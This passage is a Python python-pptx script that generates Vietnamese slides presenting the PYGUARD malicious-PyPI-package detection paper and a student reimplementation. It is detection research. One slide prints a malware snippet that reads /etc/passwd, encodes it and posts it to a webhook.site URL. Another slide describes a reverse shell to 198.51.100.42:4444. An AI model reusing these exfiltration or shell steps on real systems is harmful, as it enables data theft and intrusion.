from pptx import Presentation
from pptx.util import Inches, Pt
from pptx.dml.color import RGBColor
from pptx.enum.text import PP_ALIGN, MSO_ANCHOR
from pptx.enum.shapes import MSO_SHAPE

# Bảng màu chủ đạo (Cybersecurity Academic Theme)
NAVY_DARK = RGBColor(15, 23, 42)       # #0F172A - Header / Title bg
BLUE_ACCENT = RGBColor(37, 99, 235)    # #2563EB - Primary Accent
TEAL_ACCENT = RGBColor(13, 148, 136)   # #0D9488 - Secondary / Benign
RED_ACCENT = RGBColor(220, 38, 38)     # #DC2626 - Malicious / Alert
AMBER_ACCENT = RGBColor(217, 119, 6)   # #D97706 - Justifiable / Warning
BG_LIGHT = RGBColor(248, 250, 252)     # #F8FAFC - Slide Background
CARD_BG = RGBColor(255, 255, 255)      # #FFFFFF - Card Background
CARD_BORDER = RGBColor(203, 213, 225)  # #CBD5E1 - Border
TEXT_DARK = RGBColor(30, 41, 59)       # #1E293B - Body text
CODE_BG = RGBColor(30, 41, 59)         # #1E293B - Code block bg
WHITE = RGBColor(255, 255, 255)


def set_slide_bg(slide, color):
    background = slide.background
    fill = background.fill
    fill.solid()
    fill.fore_color.rgb = color


def add_header(slide, title_text, category_text="USENIX SECURITY '26 | MINI-PYGUARD PROJECT"):
    banner = slide.shapes.add_shape(
        MSO_SHAPE.RECTANGLE, Inches(0), Inches(0), Inches(13.333), Inches(1.15)
    )
    banner.fill.solid()
    banner.fill.fore_color.rgb = NAVY_DARK
    banner.line.fill.background()

    accent = slide.shapes.add_shape(
        MSO_SHAPE.RECTANGLE, Inches(0), Inches(1.10), Inches(13.333), Inches(0.06)
    )
    accent.fill.solid()
    accent.fill.fore_color.rgb = BLUE_ACCENT
    accent.line.fill.background()

    tf = banner.text_frame
    tf.word_wrap = True
    tf.margin_left = Inches(0.6)
    tf.margin_top = Inches(0.15)

    p_cat = tf.paragraphs[0]
    p_cat.text = category_text.upper()
    p_cat.font.size = Pt(10)
    p_cat.font.bold = True
    p_cat.font.color.rgb = RGBColor(147, 197, 253)
    p_cat.font.name = "Segoe UI"

    p_title = tf.add_paragraph()
    p_title.text = title_text
    p_title.font.size = Pt(24)
    p_title.font.bold = True
    p_title.font.color.rgb = WHITE
    p_title.font.name = "Segoe UI"


def add_card(
    slide,
    left,
    top,
    width,
    height,
    title="",
    bg_color=CARD_BG,
    border_color=CARD_BORDER,
    header_color=None,
):
    card = slide.shapes.add_shape(
        MSO_SHAPE.ROUNDED_RECTANGLE, Inches(left), Inches(top), Inches(width), Inches(height)
    )
    card.adjustments[0] = 0.03
    card.fill.solid()
    card.fill.fore_color.rgb = bg_color
    if border_color:
        card.line.color.rgb = border_color
        card.line.width = Pt(1.5)
    else:
        card.line.fill.background()

    if header_color and title:
        header = slide.shapes.add_shape(
            MSO_SHAPE.ROUNDED_RECTANGLE, Inches(left), Inches(top), Inches(width), Inches(0.48)
        )
        header.adjustments[0] = 0.03
        header.fill.solid()
        header.fill.fore_color.rgb = header_color
        header.line.fill.background()
        tf = header.text_frame
        tf.vertical_anchor = MSO_ANCHOR.MIDDLE
        p = tf.paragraphs[0]
        p.text = title
        p.font.size = Pt(13.5)
        p.font.bold = True
        p.font.color.rgb = WHITE
        p.font.name = "Segoe UI"
        p.alignment = PP_ALIGN.CENTER

    return card


def add_bullets(slide, left, top, width, height, items, font_size=13.5, text_color=TEXT_DARK):
    tb = slide.shapes.add_textbox(Inches(left), Inches(top), Inches(width), Inches(height))
    tf = tb.text_frame
    tf.word_wrap = True
    for i, item in enumerate(items):
        p = tf.paragraphs[0] if i == 0 else tf.add_paragraph()
        p.text = item
        p.font.size = Pt(font_size)
        p.font.color.rgb = text_color
        p.font.name = "Segoe UI"
        p.space_after = Pt(7)
    return tb


def add_code_box(slide, left, top, width, height, code_text, title="", font_size=10.5):
    box = slide.shapes.add_shape(
        MSO_SHAPE.ROUNDED_RECTANGLE, Inches(left), Inches(top), Inches(width), Inches(height)
    )
    box.adjustments[0] = 0.02
    box.fill.solid()
    box.fill.fore_color.rgb = CODE_BG
    box.line.color.rgb = BLUE_ACCENT
    box.line.width = Pt(1)

    tf = box.text_frame
    tf.word_wrap = True
    tf.margin_left = Inches(0.18)
    tf.margin_right = Inches(0.15)
    tf.margin_top = Inches(0.12)

    if title:
        p0 = tf.paragraphs[0]
        p0.text = f"# {title}"
        p0.font.size = Pt(font_size)
        p0.font.bold = True
        p0.font.color.rgb = RGBColor(147, 197, 253)
        p0.font.name = "Consolas"
        p = tf.add_paragraph()
    else:
        p = tf.paragraphs[0]

    p.text = code_text
    p.font.size = Pt(font_size)
    p.font.color.rgb = RGBColor(226, 232, 240)
    p.font.name = "Consolas"


def create_presentation():
    prs = Presentation()
    prs.slide_width = Inches(13.333)
    prs.slide_height = Inches(7.5)
    blank_layout = prs.slide_layouts[6]

    # =========================================================================
    # SLIDE 1: TRANG BÌA (TITLE SLIDE)
    # =========================================================================
    s1 = prs.slides.add_slide(blank_layout)
    set_slide_bg(s1, NAVY_DARK)

    deco = s1.shapes.add_shape(
        MSO_SHAPE.RECTANGLE, Inches(12.8), Inches(0), Inches(0.533), Inches(7.5)
    )
    deco.fill.solid()
    deco.fill.fore_color.rgb = BLUE_ACCENT
    deco.line.fill.background()

    tb = s1.shapes.add_textbox(Inches(1.0), Inches(1.15), Inches(11.0), Inches(5.4))
    tf = tb.text_frame
    tf.word_wrap = True

    p = tf.paragraphs[0]
    p.text = "BÁO CÁO ĐỒ ÁN MÔN HỌC | AN TOÀN HỆ THỐNG & PHẦN MỀM"
    p.font.size = Pt(13)
    p.font.bold = True
    p.font.color.rgb = RGBColor(96, 165, 250)
    p.font.name = "Segoe UI"
    p.space_after = Pt(16)

    p2 = tf.add_paragraph()
    p2.text = (
        "Cutting the Gordian Knot: Phát hiện Gói PyPI Độc hại qua "
        "Khung Khai phá Tri thức Hành vi (PYGUARD)"
    )
    p2.font.size = Pt(31)
    p2.font.bold = True
    p2.font.color.rgb = WHITE
    p2.font.name = "Segoe UI"
    p2.space_after = Pt(18)

    p3 = tf.add_paragraph()
    p3.text = (
        "Đọc hiểu Công bố Khoa học (USENIX Security '26) & Triển khai Hệ thống "
        "Mini-PYGUARD (Contributions 2 & 3) với Gemini 3.5 Flash-Lite"
    )
    p3.font.size = Pt(18)
    p3.font.color.rgb = RGBColor(203, 213, 225)
    p3.font.name = "Segoe UI"
    p3.space_after = Pt(34)

    p4 = tf.add_paragraph()
    p4.text = (
        "• Bài báo gốc: Wenbo Guo et al. (NTU, Nankai, Sichuan, Imperial Global Singapore) - USENIX Security 2026\n"
        "• Trọng tâm triển khai: Ngữ cảnh tấn công PyPI + Contribution 2 (Behavioral Triple Abstraction) + Contribution 3 (RAG)\n"
        "• Công nghệ: Python AST Alias Resolution, Taxonomy (Action-Object-Intention), Dual-Layer Knowledge, Gemini 3.5 Flash-Lite"
    )
    p4.font.size = Pt(14)
    p4.font.color.rgb = RGBColor(148, 163, 184)
    p4.font.name = "Segoe UI"

    # =========================================================================
    # SLIDE 2: ĐỌC HIỂU CÔNG BỐ - BỐI CẢNH & BÀI TOÁN
    # =========================================================================
    s2 = prs.slides.add_slide(blank_layout)
    set_slide_bg(s2, BG_LIGHT)
    add_header(s2, "1. Đọc hiểu Công bố: Bối cảnh & Hạn chế của Công cụ Hiện hành")

    add_card(s2, 0.6, 1.5, 5.8, 5.4, "Bối cảnh Tấn công Chuỗi cung ứng PyPI", header_color=NAVY_DARK)
    add_bullets(s2, 0.85, 2.2, 5.3, 4.5, [
        "• PyPI lưu trữ >400,000 gói với hàng tỷ lượt tải mỗi năm, trở thành mục tiêu trọng yếu của tấn công chuỗi cung ứng (Typosquatting, Dependency Confusion, Code Injection).",
        "• Năm 2023 ghi nhận 116 gói độc hại có >10,000 lượt tải; nhóm APT Lazarus phát tán nhiều gói giả mạo đạt 300–1,200 lượt tải/gói.",
        "• 94.4% gói độc hại kích hoạt ngay lúc cài đặt (install-time trong setup.py) và 82.8% thực thi lệnh hệ thống hoặc đánh cắp dữ liệu.",
        "• Các công cụ hiện tại chia làm 3 nhánh: Phân tích tĩnh (Bandit4Mal, GuardDog, OSSGadget), Phân tích động (DySec) và Học máy (Cerebro, SAP)."
    ], font_size=14)

    add_card(s2, 6.8, 1.5, 5.9, 5.4, "Tại sao Công cụ Hiện tại Thất bại? (15–30% False Positive)", header_color=RED_ACCENT)
    add_bullets(s2, 7.05, 2.2, 5.4, 4.5, [
        "• Báo động giả khổng lồ (15% – 30%): Gắn cờ nhầm ~1/3 số gói hợp lệ, tạo ra >4,000 cảnh báo sai mỗi tuần gây hiện tượng 'Alert Fatigue'.",
        "• Nguyên nhân 1 — Luật cú pháp thô (Coarse-grained Rules): Chỉ bắt tên hàm/API rời rạc (urlopen, b64encode, exec) mà bỏ qua luồng dữ liệu.",
        "• Nguyên nhân 2 — Mù ngữ cảnh (Context-Blind): Không phân biệt được cùng một chuỗi API đang phục vụ tính năng hợp lệ hay đang rò rỉ dữ liệu nhạy cảm.",
        "• Ý tưởng đột phá của PYGUARD: Biến chính các ca False Positive & False Negative của công cụ cũ thành Tri thức Hành vi (Behavioral Knowledge)."
    ], font_size=14)

    # =========================================================================
    # SLIDE 3: MOTIVATING EXAMPLE (FIGURE 1 TRONG PAPER)
    # =========================================================================
    s3 = prs.slides.add_slide(blank_layout)
    set_slide_bg(s3, BG_LIGHT)
    add_header(s3, "2. Ví dụ Động lực (Figure 1): Sự tương đồng API gây Báo động giả")

    add_card(s3, 0.6, 1.45, 5.4, 5.55, "Mã Độc hại: gmgeoip (v0.0.2) — Đánh cắp dữ liệu", header_color=RED_ACCENT)
    add_code_box(s3, 0.85, 2.1, 4.9, 2.45, (
        "import base64, urllib.request, urllib.parse\n\n"
        "data = '|'.join(open('/etc/passwd').readlines())\n"
        "enc = base64.b64encode(data.encode())\n"
        "body = urllib.parse.urlencode({'data': enc}).encode()\n"
        "urllib.request.urlopen('https://webhook.site/...', body)"
    ), title="samples/paper_fig1_malicious_gmgeoip.py")
    add_bullets(s3, 0.85, 4.7, 4.9, 2.15, [
        "• Nguồn dữ liệu: Đọc file nhạy cảm hệ thống (/etc/passwd).",
        "• Luồng biến đổi: Mã hóa Base64 -> URL-encode TRƯỚC khi gửi.",
        "• Đích đến: Máy chủ thu thập ngoại vi (webhook.site).",
        "• Bản chất: Exfiltration (Rò rỉ thông tin nhạy cảm) -> MALICIOUS."
    ], font_size=13)

    mid_box = add_card(
        s3, 6.15, 2.5, 1.05, 3.4, "", bg_color=RGBColor(254, 243, 199), border_color=AMBER_ACCENT
    )
    tf_mid = mid_box.text_frame
    tf_mid.word_wrap = True
    p_m = tf_mid.paragraphs[0]
    p_m.text = "CÙNG\nAPI\n---\nurlencode\n+\nb64encode\n+\nHTTP Req"
    p_m.font.size = Pt(11)
    p_m.font.bold = True
    p_m.font.color.rgb = AMBER_ACCENT
    p_m.alignment = PP_ALIGN.CENTER

    add_card(s3, 7.35, 1.45, 5.4, 5.55, "Mã Hợp lệ: gen_wrappers (v0.7.1) — Bị báo nhầm!", header_color=TEAL_ACCENT)
    add_code_box(s3, 7.6, 2.1, 4.9, 2.45, (
        "import base64, os, urllib.parse, urllib.request\n\n"
        "port = os.environ.get('PORT_CMFY', '8889')\n"
        "q = urllib.parse.urlencode({'filename': fname})\n"
        "resp = urllib.request.urlopen(f'http://localhost:{port}/view?{q}')\n"
        "return base64.b64encode(resp.read()).decode('utf-8')"
    ), title="samples/paper_fig1_benign_gen_wrappers.py")
    add_bullets(s3, 7.6, 4.7, 4.9, 2.15, [
        "• Bandit4Mal, GuardDog, OSSGadget đều báo độc hại (False Positive)!",
        "• Nguồn dữ liệu: Chỉ đọc biến cấu hình cổng nội bộ (PORT_CMFY).",
        "• Đích đến & Luồng: Tải ảnh từ localhost rồi mới mã hóa Base64 để hiển thị.",
        "• Bản chất: Xử lý ảnh cục bộ hợp lệ -> BENIGN."
    ], font_size=13)

    # =========================================================================
    # SLIDE 4: TỔNG QUAN KIẾN TRÚC PYGUARD & 4 ĐÓNG GÓP
    # =========================================================================
    s4 = prs.slides.add_slide(blank_layout)
    set_slide_bg(s4, BG_LIGHT)
    add_header(s4, "3. Kiến trúc Tổng thể PYGUARD & 4 Đóng góp Khoa học (Contributions)")

    stages = [
        ("STAGE 1: Behavior Pattern Mining",
         "Quét 18,137 gói PyPI bằng 4 công cụ tĩnh -> Trích xuất ngữ cảnh -> Khai phá phân cấp PrefixSpan (Algorithm 1) -> 304 Patterns.",
         NAVY_DARK),
        ("STAGE 2: LLM Semantic Abstraction",
         "Trừu tượng hóa lệnh gọi API & mã làm rối thành bộ ba (Action, Object, Intention) dựa trên 327 nhãn Taxonomy bằng LLM.",
         BLUE_ACCENT),
        ("STAGE 3: Knowledge-Driven Detection",
         "Kết hợp đối sánh mẫu tất định (278 Deterministic) với suy luận ngữ cảnh RAG (26 Justifiable) để loại bỏ False Positives.",
         TEAL_ACCENT)
    ]
    for idx, (st_title, st_desc, st_color) in enumerate(stages):
        left_pos = 0.6 + idx * 4.15
        add_card(s4, left_pos, 1.45, 3.9, 2.2, st_title, header_color=st_color)
        add_bullets(s4, left_pos + 0.15, 2.05, 3.6, 1.5, [st_desc], font_size=13)

    add_card(s4, 0.6, 3.95, 12.15, 3.05, "4 Đóng góp Chính của Công bố & Phạm vi Đồ án Lựa chọn", header_color=NAVY_DARK)
    add_bullets(s4, 0.85, 4.55, 11.6, 2.3, [
        "• Contribution 1 (Empirical Pattern Mining): Phân tích thất bại trên 18,137 gói PyPI, rút trích 304 mẫu hành vi phân biệt (278 Deterministic, 26 Justifiable).",
        "• [TRỌNG TÂM ĐỒ ÁN] Contribution 2 (LLM-Driven Semantic Behavioral Abstraction): Chuyển đổi thao tác chương trình cụ thể thành bộ ba hành vi ngữ nghĩa chuẩn hóa, nhận diện xuyên qua biến thể cú pháp và làm rối mã (Aliasing/Obfuscation).",
        "• [MỞ RỘNG ĐỒ ÁN] Contribution 3 (RAG-Enhanced Detection Framework): Tích hợp tri thức 2 tầng (Distinction Rules + Case Knowledge) đạt độ chính xác 99.50%, chỉ 2 False Positives (so với 1,927–2,117 của công cụ cũ) và 98.28% trên mã làm rối.",
        "• Contribution 4 (Real-world & Cross-ecosystem Impact): Phát hiện 219 gói độc hại mới trên PyPI (được PyPI xác nhận gỡ bỏ) và đạt 98.07% trên NPM."
    ], font_size=13)

    # =========================================================================
    # SLIDE 5: TRIỂN KHAI NGỮ CẢNH TẤN CÔNG
    # =========================================================================
    s5 = prs.slides.add_slide(blank_layout)
    set_slide_bg(s5, BG_LIGHT)
    add_header(s5, "4. Triển khai Ngữ cảnh Tấn công (Attack Scenarios) trong Đồ án")

    scenarios = [
        ("Kịch bản 1: Đánh cắp Biến môi trường qua biến thể Thư viện Mạng",
         "• File: malicious_variant_a.py (requests.post) & malicious_variant_b.py (urllib.request)\n"
         "• Hành vi: Thu thập khóa bí mật API_TOKEN từ môi trường và gửi ra máy chủ thu thập.\n"
         "• Mục tiêu: Chứng minh các cách cài đặt API khác nhau đều hội tụ về cùng chuỗi hành vi ngữ nghĩa.",
         RED_ACCENT),
        ("Kịch bản 2: Đọc trộm File Hệ thống & Mã hóa Đa tầng (Paper Figure 1)",
         "• File: paper_fig1_malicious_gmgeoip.py vs. paper_fig1_benign_gen_wrappers.py\n"
         "• Hành vi: Đọc /etc/passwd -> Base64 Encode -> URL Encode -> gửi tới webhook.site.\n"
         "• Mục tiêu: Kiểm chứng khả năng phân biệt ranh giới mong manh giữa mã độc và mã hợp lệ có cùng API.",
         AMBER_ACCENT),
        ("Kịch bản 3: Né tránh Phát hiện bằng Import Aliasing & Nested Calls",
         "• File: malicious_obfuscated_alias.py\n"
         "• Hành vi: Đặt bí danh 1 ký tự (import os as _o, urllib.request as _r) và lồng hàm _r.urlopen(_r.Request(...)).\n"
         "• Mục tiêu: Vô hiệu hóa bộ lọc Regex tĩnh, thử thách khả năng giải mã Alias & suy luận luồng dữ liệu của Gemini.",
         BLUE_ACCENT),
        ("Kịch bản 4: Thiết lập Kết nối Ngược (Deterministic Reverse Shell)",
         "• File: malicious_reverse_shell.py\n"
         "• Hành vi: Mở socket TCP tới máy chủ C2 (198.51.100.42:4444) và gắn luồng I/O vào tiến trình /bin/sh -i.\n"
         "• Mục tiêu: Kiểm thử luồng bắt nhanh tất định (Deterministic Malicious-Only) không tốn truy vấn RAG.",
         NAVY_DARK)
    ]

    positions = [(0.6, 1.45), (6.8, 1.45), (0.6, 4.35), (6.8, 4.35)]
    for (title, body, color), (x, y) in zip(scenarios, positions):
        add_card(s5, x, y, 5.9, 2.65, title, header_color=color)
        add_bullets(s5, x + 0.2, y + 0.6, 5.5, 1.9, body.split("\n"), font_size=13)

    # =========================================================================
    # SLIDE 6: KIẾN TRÚC HỆ THỐNG MINI-PYGUARD (CẬP NHẬT MỚI NHẤT)
    # =========================================================================
    s6 = prs.slides.add_slide(blank_layout)
    set_slide_bg(s6, BG_LIGHT)
    add_header(s6, "5. Thiết kế Kiến trúc Hệ thống Thực nghiệm Mini-PYGUARD")

    add_code_box(s6, 0.6, 1.45, 4.65, 5.55, (
        "mini-pyguard/\n"
        "├── .env                      # GEMINI_API_KEY & MODEL\n"
        "├── requirements.txt          # google-genai, dotenv\n"
        "├── knowledge/\n"
        "│   ├── taxonomy.json         # Action Taxonomy (11 nhóm)\n"
        "│   ├── object_classification.json    # Object Taxonomy\n"
        "│   ├── intention_classification.json # Intention Taxonomy\n"
        "│   └── patterns.json         # Dual-Layer Knowledge Base\n"
        "├── samples/                  # 13 Benign/Malicious Files\n"
        "└── src/\n"
        "    ├── config.py             # gemini-3.5-flash-lite\n"
        "    ├── extractor.py          # Stage 1: Alias-Aware AST\n"
        "    ├── taxonomy.py           # 3-Taxonomy Loader\n"
        "    ├── llm_mapper.py         # Stage 2: Triple Extractor\n"
        "    ├── pattern_matcher.py    # Stage 3: Subsequence Match\n"
        "    ├── rag_verifier.py       # Stage 4: RAG Reasoning\n"
        "    └── main.py               # CLI & Benchmark Runner"
    ), title="Cấu trúc Dự án Mini-PYGUARD (Đồng bộ 3 Taxonomy)", font_size=10)

    add_card(s6, 5.5, 1.45, 7.25, 5.55, "Luồng Xử lý 4 Giai đoạn & Cơ chế Ổn định API", header_color=NAVY_DARK)
    add_bullets(s6, 5.75, 2.08, 6.8, 4.8, [
        "1. Stage 1 — Alias-Aware AST Extractor (src/extractor.py):\n"
        "   Phân tích tĩnh không thực thi mã, giải mã import ... as ... & getattr, duyệt post-order bảo toàn thứ tự hàm lồng nhau, khử nhiễu .encode()/.decode().",
        "2. Stage 2 — Behavioral Triple Mapper (src/llm_mapper.py — Contribution 2):\n"
        "   Trích xuất bộ ba chuẩn (Action, Object, Intention) theo 3 bảng phân loại bằng chế độ Hybrid hoặc --force-llm với gemini-3.5-flash-lite.",
        "3. Stage 3 — Subsequence Pattern Matching (src/pattern_matcher.py):\n"
        "   Đối sánh chuỗi con bảo toàn thứ tự (không yêu cầu liền kề) chống kỹ thuật chèn mã rác (junk code insertion).",
        "4. Stage 4 — Knowledge-Driven RAG Verifier (src/rag_verifier.py — Contribution 3):\n"
        "   Phán quyết tức thì cho Deterministic Patterns; kích hoạt RAG với Distinction Rules & Reference Cases cho Justifiable Patterns.",
        "• Độ ổn định (Resilience): Tích hợp Auto-Retry Exponential Backoff (2s->4s->8s) và Deterministic Fallback khi API gặp lỗi quá tải tạm thời 503/429."
    ], font_size=12.5)

    # =========================================================================
    # SLIDE 7: CHI TIẾT CONTRIBUTION 2 (TRIPLE EXTRACTION LOG THẬT)
    # =========================================================================
    s7 = prs.slides.add_slide(blank_layout)
    set_slide_bg(s7, BG_LIGHT)
    add_header(s7, "6. Triển khai Contribution 2: Bộ ba Hành vi (Action, Object, Intention)")

    add_card(s7, 0.6, 1.45, 5.75, 5.5, "Trừu tượng hóa Ngữ nghĩa & Theo vết Luồng Dữ liệu", header_color=BLUE_ACCENT)
    add_bullets(s7, 0.85, 2.08, 5.3, 4.7, [
        "• Chuẩn hóa 3 chiều như Repo gốc (triple_analyzer.py):\n"
        "  Mỗi thao tác code được ánh xạ thành bộ ba (Action, Object, Intention) giúp phân biệt rõ bản chất ngay từ Stage 2.",
        "• Đối chứng Object & Intention trên cùng chuỗi API:\n"
        "  - Đọc API_TOKEN -> (get_env_var, sensitive_env_credential, credential_harvesting)\n"
        "  - Đọc PORT_CMFY -> (get_env_var, config_env_variable, config_retrieval)",
        "• Khả năng truy ngược luồng dữ liệu (Data-flow Reasoning):\n"
        "  Ở dòng 8 (_p.urlencode({'k': secret})), Gemini tự nhận diện biến secret xuất phát từ API_TOKEN ở dòng 7 để gán đúng Object = sensitive_env_credential.",
        "• Bất biến trước Alias & Obfuscation:\n"
        "  Khôi phục chính xác _o.getenv, _p.urlencode, _r.Request, _r.urlopen theo đúng thứ tự thực thi."
    ], font_size=12.8)

    add_card(s7, 6.6, 1.45, 6.15, 5.5, "Log Chạy Thật: malicious_obfuscated_alias.py (--force-llm)", header_color=NAVY_DARK)
    add_code_box(s7, 6.82, 2.08, 5.7, 4.7, (
        "[1] Line 7: os.getenv (resolved from alias _o.getenv)\n"
        "    Code  : _o.getenv('API_TOKEN')\n"
        "    Triple: (get_env_var, sensitive_env_credential,\n"
        "             credential_harvesting) [conf=0.95]\n\n"
        "[2] Line 8: urllib.parse.urlencode (from _p.urlencode)\n"
        "    Code  : _p.urlencode({'k': secret})\n"
        "    Triple: (encode_url_parameters, sensitive_env_credential,\n"
        "             credential_harvesting) [conf=0.95]\n\n"
        "[3] Line 9: urllib.request.Request (from _r.Request)\n"
        "    Triple: (build_http_request, network_request_object,\n"
        "             request_preparation) [conf=0.95]\n\n"
        "[4] Line 9: urllib.request.urlopen (from _r.urlopen)\n"
        "    Triple: (open_url_connection, external_endpoint_url,\n"
        "             external_data_submission) [conf=0.95]\n\n"
        "=> Sequence: get_env_var -> encode_url_parameters\n"
        "             -> build_http_request -> open_url_connection"
    ), title="Output thực tế từ gemini-3.5-flash-lite", font_size=9.8)

    # =========================================================================
    # SLIDE 8: CHI TIẾT CONTRIBUTION 3 (DUAL-LAYER KNOWLEDGE & RAG)
    # =========================================================================
    s8 = prs.slides.add_slide(blank_layout)
    set_slide_bg(s8, BG_LIGHT)
    add_header(s8, "7. Mở rộng Contribution 3: Suy luận Ngữ cảnh dựa trên Tri thức (RAG)")

    add_card(s8, 0.6, 1.45, 5.9, 5.5, "Cơ sở Tri thức 2 Tầng: Deterministic vs. Justifiable", header_color=TEAL_ACCENT)
    add_bullets(s8, 0.85, 2.08, 5.4, 4.7, [
        "• Tầng 1 — Pattern Knowledge (knowledge/patterns.json):\n"
        "  - Deterministic Patterns (Tất định): Xuất hiện độc quyền 100% ở một lớp (vd: reverse_shell_establishment -> MALICIOUS ngay lập tức; standalone_file_reading -> BENIGN). Không tốn truy vấn LLM ở Stage 4.\n"
        "  - Justifiable Patterns (Vùng xám): Xuất hiện ở cả gói tốt và xấu (vd: get_env_var -> encode_url_parameters -> open_url_connection), bắt buộc đi kèm Distinction Rules.",
        "• Tầng 2 — Case Knowledge (Reference Implementations):\n"
        "  - Lưu các ca mẫu đối chứng Benign Cases (gen_wrappers) và Malicious Cases (gmgeoip) để làm ngữ cảnh Few-shot cho Gemini.",
        "• Tại sao cần kết hợp Contrib 2 + Contrib 3?\n"
        "  Contrib 2 phá lớp vỏ cú pháp/obfuscation (chống False Negative); Contrib 3 phân xử ý đồ ngữ cảnh (triệt tiêu False Positive)."
    ], font_size=12.8)

    add_card(s8, 6.8, 1.45, 5.95, 5.5, "Đối chứng Phán quyết của RAG Verifier trên Figure 1", header_color=NAVY_DARK)
    add_code_box(s8, 7.05, 2.08, 5.45, 2.25, (
        "File: paper_fig1_benign_gen_wrappers.py\n"
        "Matched: [JUSTIFIABLE] env_collection_then_request\n"
        "Verdict: BENIGN (Confidence: 0.99)\n"
        "Reasoning: Retrieves local config (PORT_CMFY) solely to\n"
        "define localhost port. Query carries normal filename data,\n"
        "matching the benign reference case from Figure 1."
    ), title="Khử Báo động giả (False Positive Elimination)")

    add_code_box(s8, 7.05, 4.48, 5.45, 2.25, (
        "File: paper_fig1_malicious_gmgeoip.py\n"
        "Matched: [JUSTIFIABLE] file_read_encode_and_exfiltrate\n"
        "Verdict: MALICIOUS (Confidence: 1.00)\n"
        "Reasoning: Reads sensitive system file '/etc/passwd',\n"
        "encodes via Base64 & URL encoding, and exfiltrates to\n"
        "external webhook ('https://webhook.site/67e7-4f-b4e')."
    ), title="Bắt chính xác Mã độc (True Positive Detection)")

    # =========================================================================
    # SLIDE 9: BẢNG KẾT QUẢ THỰC NGHIỆM TRÊN 13 MẪU
    # =========================================================================
    s9 = prs.slides.add_slide(blank_layout)
    set_slide_bg(s9, BG_LIGHT)
    add_header(s9, "8. Kết quả Thực nghiệm Toàn diện trên Tập Mẫu (13/13 — 100% Accuracy)")

    rows_data = [
        ("Tên File Mẫu (samples/)", "Nhãn Thực", "Actions", "Luồng Quyết định (Decision Path)", "Phán quyết"),
        ("benign_config_only.py", "BENIGN", "1", "Deterministic Benign / No Suspicious Subseq", "BENIGN (0.95)"),
        ("benign_file_read.py", "BENIGN", "1", "Deterministic Benign (standalone_file_reading)", "BENIGN (0.95)"),
        ("benign_http_post.py", "BENIGN", "1", "Deterministic Benign / No Suspicious Subseq", "BENIGN (0.95)"),
        ("benign_request_build.py", "BENIGN", "1", "Deterministic Benign / No Suspicious Subseq", "BENIGN (0.95)"),
        ("suspicious_encoded_request.py", "BENIGN", "2", "Deterministic Benign / No Suspicious Subseq", "BENIGN (0.95)"),
        ("suspicious_post_only.py", "BENIGN", "1", "Deterministic Benign / No Suspicious Subseq", "BENIGN (0.95)"),
        ("benign_variant.py", "BENIGN", "2", "RAG Contextual Reasoning (gemini-3.5-flash-lite)", "BENIGN (0.99)"),
        ("paper_fig1_benign_gen_wrappers.py", "BENIGN", "5", "RAG Contextual Reasoning (gemini-3.5-flash-lite)", "BENIGN (0.99)"),
        ("malicious_reverse_shell.py", "MALICIOUS", "2", "Deterministic Pattern Match (malicious_only)", "MALICIOUS (1.00)"),
        ("malicious_variant_a.py", "MALICIOUS", "2", "RAG Contextual Reasoning (gemini-3.5-flash-lite)", "MALICIOUS (0.99)"),
        ("malicious_variant_b.py", "MALICIOUS", "4", "RAG Contextual Reasoning (gemini-3.5-flash-lite)", "MALICIOUS (0.99)"),
        ("malicious_obfuscated_alias.py", "MALICIOUS", "4", "RAG Contextual Reasoning (gemini-3.5-flash-lite)", "MALICIOUS (0.99)"),
        ("paper_fig1_malicious_gmgeoip.py", "MALICIOUS", "4", "RAG Contextual Reasoning (gemini-3.5-flash-lite)", "MALICIOUS (1.00)"),
    ]

    table_shape = s9.shapes.add_table(
        len(rows_data), 5, Inches(0.6), Inches(1.4), Inches(12.13), Inches(5.7)
    )
    table = table_shape.table
    col_widths = [Inches(3.4), Inches(1.25), Inches(0.95), Inches(4.63), Inches(1.9)]
    for i, w in enumerate(col_widths):
        table.columns[i].width = w

    for r_idx, row in enumerate(rows_data):
        for c_idx, val in enumerate(row):
            cell = table.cell(r_idx, c_idx)
            cell.text = val
            cell.vertical_anchor = MSO_ANCHOR.MIDDLE
            p = cell.text_frame.paragraphs[0]
            p.font.name = "Segoe UI"
            if r_idx == 0:
                cell.fill.solid()
                cell.fill.fore_color.rgb = NAVY_DARK
                p.font.size = Pt(11)
                p.font.bold = True
                p.font.color.rgb = WHITE
            else:
                cell.fill.solid()
                is_mal = "MALICIOUS" in row[1]
                cell.fill.fore_color.rgb = RGBColor(254, 242, 242) if is_mal else RGBColor(240, 253, 244)
                p.font.size = Pt(10.5)
                p.font.bold = (c_idx in (0, 4))
                p.font.color.rgb = (
                    RED_ACCENT if (c_idx == 4 and is_mal)
                    else (TEAL_ACCENT if c_idx == 4 else TEXT_DARK)
                )

    # =========================================================================
    # SLIDE 10: SO SÁNH MINI-PYGUARD VỚI REPO CHÍNH THỨC (lxyeternal/PyGuard)
    # =========================================================================
    s10 = prs.slides.add_slide(blank_layout)
    set_slide_bg(s10, BG_LIGHT)
    add_header(s10, "9. Đối chiếu Đồ án Mini-PYGUARD với Repo Chính thức (lxyeternal/PyGuard)")

    cmp_rows = [
        ("Thành phần Kiến trúc", "Repo Chính thức (lxyeternal/PyGuard)", "Đồ án Thực nghiệm (mini-pyguard)"),
        ("Trích xuất Ngữ cảnh\n(Stage 1)",
         "Chạy 4 tool ngoài (Bandit4Mal, GuardDog, OSSGadget, PyPIWareCheck) + dùng LLM cắt Code Slicing.",
         "Tự xây dựng Alias-Aware AST Extractor (src/extractor.py): không cần 4 tool ngoài, tiết kiệm token LLM."),
        ("Phân loại & Bộ ba\n(Contribution 2)",
         "Card Sorting tự động bằng GPT-4.1 trên 13,834 API -> 327 hành vi + 4 file JSON (Action, Object, Intention).",
         "Đồng bộ đầy đủ 3 bảng phân loại (Action, Object, Intention) ở quy mô tinh gọn (11 nhóm, 33 hành vi) + Hybrid/--force-llm."),
        ("Khai phá Mẫu\n(Pattern Mining)",
         "Chạy PrefixSpan (Algorithm 1) + Greedy Set Cover trên 18,137 gói PyPI -> 304 patterns.",
         "Thiết kế có chọn lọc 7 mẫu cốt lõi (Deterministic & Justifiable) bao phủ đủ 4 kịch bản tấn công trọng điểm."),
        ("Cơ chế Truy xuất RAG\n(Contribution 3)",
         "FAISS Vector Store + text-embedding-3-large (3072 chiều) tìm Top-K tương đồng.",
         "Pattern-Indexed Lookup (Subsequence Matching) truy xuất trực tiếp Distinction Rules & Reference Cases."),
        ("Hạ tầng LLM & Phạm vi",
         "OpenAI/DeepSeek/Qwen + Embedding API; quét cấp Package (PyPI & NPM) kèm phân tích README.",
